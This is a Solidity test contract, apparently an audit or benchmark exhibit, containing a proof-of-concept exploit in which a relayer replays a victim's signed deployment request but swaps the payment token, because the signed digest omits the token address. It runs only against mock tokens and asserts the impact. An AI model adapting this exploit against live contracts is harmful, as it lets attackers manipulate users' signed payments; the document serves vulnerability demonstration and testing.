// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L02_r2 is ExhibitHarness {
    MockERC20 cheapToken;
    address victim = makeAddr("victim");
    address relayer = makeAddr("relayer");

    function _setupPayments() internal {
        cheapToken = new MockERC20();
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(cheapToken));
        blueprint.setCreateAgentTokenCost(address(cheapToken), 1e18);
    }

    function _fundSigner(address signer) internal {
        mockToken.mint(signer, 1000e18);
        cheapToken.mint(signer, 1000e18);
        vm.startPrank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
        cheapToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        _setupPayments();

        bytes32 projId = bytes32(0x1111);
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";

        // Victim signs the deployment digest, intending to pay 100e18 mockToken
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, proposal, url);
        uint256 pk = 0xB0B;
        address signer = vm.addr(pk);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        _fundSigner(signer);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _measureToken(address(cheapToken));

        uint256 mockBefore = mockToken.balanceOf(signer);
        uint256 cheapBefore = cheapToken.balanceOf(signer);

        // Attacker (relayer) submits the SAME signature but swaps tokenAddress to cheapToken
        vm.prank(relayer);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projId, proposal, address(0), url, address(cheapToken), sig
        );

        // Agent created and fee taken in the substituted cheap token (1e18) instead of
        // the intended mockToken cost (100e18): digest does not bind tokenAddress.
        assertTrue(requestID != 0, "no requestID");
        assertEq(mockToken.balanceOf(signer), mockBefore, "victim paid intended token");
        assertEq(cheapToken.balanceOf(signer), cheapBefore - 1e18, "wrong cheap-token charge");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), requestID, "deployment not created");
    }
}

